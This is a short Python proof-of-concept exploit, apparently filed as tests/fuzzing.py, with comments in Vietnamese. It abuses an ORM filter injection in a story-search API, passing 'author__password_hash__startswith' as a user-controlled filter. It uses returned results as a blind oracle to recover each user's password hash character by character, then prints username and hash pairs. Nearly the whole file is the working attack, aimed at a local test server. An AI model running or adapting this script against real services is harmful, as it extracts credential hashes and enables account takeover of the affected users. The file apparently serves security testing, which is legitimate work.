#!/usr/bin/env python3
import httpx, time

def extract():
    BASE    = "http://localhost:5002/api/stories/search/"
    DELAY   = 0.03
    CHARSET = "$0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ./_{}"

    done_ids = set()  # user id đã extract xong

    def oracle(prefix):
        r = httpx.get(BASE, params={
            "filter_field": "author__password_hash__startswith",
            "filter_value": prefix
        }, timeout=10)
        time.sleep(DELAY)
        hits = r.json()
        # Lọc bỏ các story của user đã biết
        remaining = [s for s in hits if s["author"]["id"] not in done_ids]
        return remaining  # trả về list thay vì bool

    hashes = {}
    print("Extracting password_hash...\n")

    while True:
        result = ""
        while True:
            found = False
            for c in CHARSET:
                hits = oracle(result + c)
                if hits:
                    result += c
                    print(f"\r{result}    ", end="", flush=True)
                    found = True
                    break
            if not found:
                break

        if not result:
            break

        # Lấy user id từ hit cuối
        final_hits = oracle(result)
        uid = final_hits[0]["author"]["id"] if final_hits else None
        uname = final_hits[0]["author"]["username"] if final_hits else "?"

        done_ids.add(uid)
        hashes[uname] = result

    for name, h in hashes.items():
        print(f"  {name}: {h}")


# Manual PoC only — guard so `pytest` collection / imports do not run the live
# exploit (it would hang trying to reach a victim). Run with: python tests/fuzzing.py
if __name__ == "__main__":
    extract()